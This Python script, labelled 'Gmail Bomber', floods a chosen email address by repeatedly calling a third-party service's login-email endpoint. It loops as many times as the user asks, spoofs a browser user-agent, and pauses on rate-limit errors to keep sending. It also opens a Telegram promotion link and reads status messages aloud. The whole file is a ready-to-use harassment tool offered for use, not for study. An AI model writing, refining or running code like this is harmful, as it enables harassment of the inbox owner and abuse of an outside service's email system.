# -*- coding: utf-8 -*-
import requests
import time
import os

# API Endpoint & Headers
url = "https://api.world3.ai/v1/user/email/login/send"
headers = {
    "accept": "application/json, text/plain, */*",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
}
os.system("xdg-open https://t.me/sabitcommunity")
logo='''
__  __ ____    ____    _    ____ ___ _____ 
|  \/  |  _ \  / ___|  / \  | __ )_ _|_   _|
| |\/| | |_) | \___ \ / _ \ |  _ \| |  | |  
| |  | |  _ <   ___) / ___ \| |_) | |  | |  
|_|  |_|_| \_\ |____/_/   \_\____/___| |_|  
'''
print(logo)

# User Input
count = int(input("How many times do you want to send the message? "))
email = input("Enter email: ")

# Clear Console & Print Info
os.system("cls" if os.name == "nt" else "clear")
print("Gmail Bomber")
print("Developer: Sabit")
print("Telegram: SABIT_x")

# Speak the Logo Text
os.system('espeak -a 100 "Gmail Bomber, Developer SABIT, Join TG at https://t.me/sabitcommunity"')

# API Bombing Loop
for i in range(count):
    params = {"email": email}
    
    try:
        response = requests.post(url, params=params, headers=headers)
        
        # 429 Error handling
        if response.status_code == 429:
            os.system('espeak -a 100 "429 Error Detected, Waiting 10 seconds"')
            print(f"({i+1}) 429 Detected! Waiting 10 seconds...")
            time.sleep(10)  # Wait for 10 seconds
            continue
        
        os.system(f'espeak -a 100 "Request {i+1} sent successfully!"')
        print(f"({i+1}) Status Code: {response.status_code}, Response: {response.text}")
    
    except Exception as e:
        os.system(f'espeak -a 100 "Error occurred: {e}"')
        print(f"Error: {e}")
    
    # Wait between requests
    time.sleep(2)

# Completion Message
os.system('espeak -a 100 "Gmail Bombing Complete, Join TG at https://t.me/sabitcommunity"')
print("\nGmail Bombing Complete!")
print("Join TG: https://t.me/MR_SABITx")